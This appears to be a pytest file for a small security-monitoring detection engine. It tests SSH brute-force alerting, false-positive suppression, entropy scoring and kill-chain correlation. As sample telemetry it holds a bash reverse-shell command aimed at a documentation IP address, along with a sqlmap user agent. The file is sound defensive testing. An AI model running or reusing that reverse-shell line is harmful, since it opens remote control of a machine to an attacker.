from __future__ import annotations

from mini_soc.config import Settings
from mini_soc.detector import DetectionEngine, shannon_entropy
from mini_soc.models import Severity, TelemetryEvent, TelemetrySource


def test_shannon_entropy_distinguishes_random_vs_normal() -> None:
    assert shannon_entropy("a9f8c7b6e5d41234567890abcdef1928374655ab7c9d") > 3.5
    assert shannon_entropy("aaaaaaa") == 0.0


def test_ssh_bruteforce_threshold_and_benign_typo() -> None:
    engine = DetectionEngine(Settings())

    # 2 failed attempts from benign internal host -> no alert
    for _ in range(2):
        ev = TelemetryEvent(
            source=TelemetrySource.WAZUH,
            event_type="ssh_auth_failure",
            src_ip="10.10.0.44",
            username="alice",
        )
        assert engine.evaluate_event(ev) is None

    # 5 failed attempts from attacker -> fires on 5th
    alerts = []
    for _ in range(5):
        ev = TelemetryEvent(
            source=TelemetrySource.WAZUH,
            event_type="ssh_auth_failure",
            src_ip="198.51.100.42",
            username="dev_operator",
        )
        res = engine.evaluate_event(ev)
        if res is not None:
            alerts.append(res)

    assert len(alerts) == 1
    assert alerts[0].rule_id == "100101"
    assert "T1110.001" in alerts[0].mitre_techniques


def test_false_positive_suppression_rules() -> None:
    engine = DetectionEngine(Settings())

    # Authorized internal scanner suppressed
    scanner_ev = TelemetryEvent(
        source=TelemetrySource.SURICATA,
        event_type="http_request",
        src_ip="10.10.0.10",
        payload={"uri": "/admin", "user_agent": "Nuclei - Audit"},
    )
    assert engine.evaluate_event(scanner_ev) is None

    # Routine ansible-bot cron modification suppressed
    cron_ev = TelemetryEvent(
        source=TelemetrySource.AUDITD,
        event_type="file_access",
        src_ip="10.10.0.5",
        username="ansible-bot",
        payload={"path": "/etc/crontab", "audit_key": "persist_cron"},
    )
    assert engine.evaluate_event(cron_ev) is None

    # Benign Microsoft DNS query suppressed
    dns_ev = TelemetryEvent(
        source=TelemetrySource.SURICATA,
        event_type="dns_query",
        src_ip="10.10.0.30",
        payload={"query": "a9f8c7b6e5d41234567890abcdef1928374655ab7c9d.microsoft.com"},
    )
    assert engine.evaluate_event(dns_ev) is None


def test_multistage_kill_chain_correlation() -> None:
    engine = DetectionEngine(Settings())

    ev1 = TelemetryEvent(
        source=TelemetrySource.SURICATA,
        event_type="http_request",
        src_ip="198.51.100.42",
        payload={"uri": "/login", "user_agent": "sqlmap/1.8"},
    )
    alert1 = engine.evaluate_event(ev1)
    assert alert1 is not None
    assert engine.correlate(alert1) is None

    ev2 = TelemetryEvent(
        source=TelemetrySource.AUDITD,
        event_type="auditd_exec",
        src_ip="198.51.100.42",
        command_line="bash -i >& /dev/tcp/198.51.100.42/4444 0>&1",
    )
    alert2 = engine.evaluate_event(ev2)
    assert alert2 is not None
    incident = engine.correlate(alert2)
    assert incident is not None
    assert incident.severity == Severity.CRITICAL
    assert set(incident.mitre_tactics) == {"Reconnaissance", "Execution"}
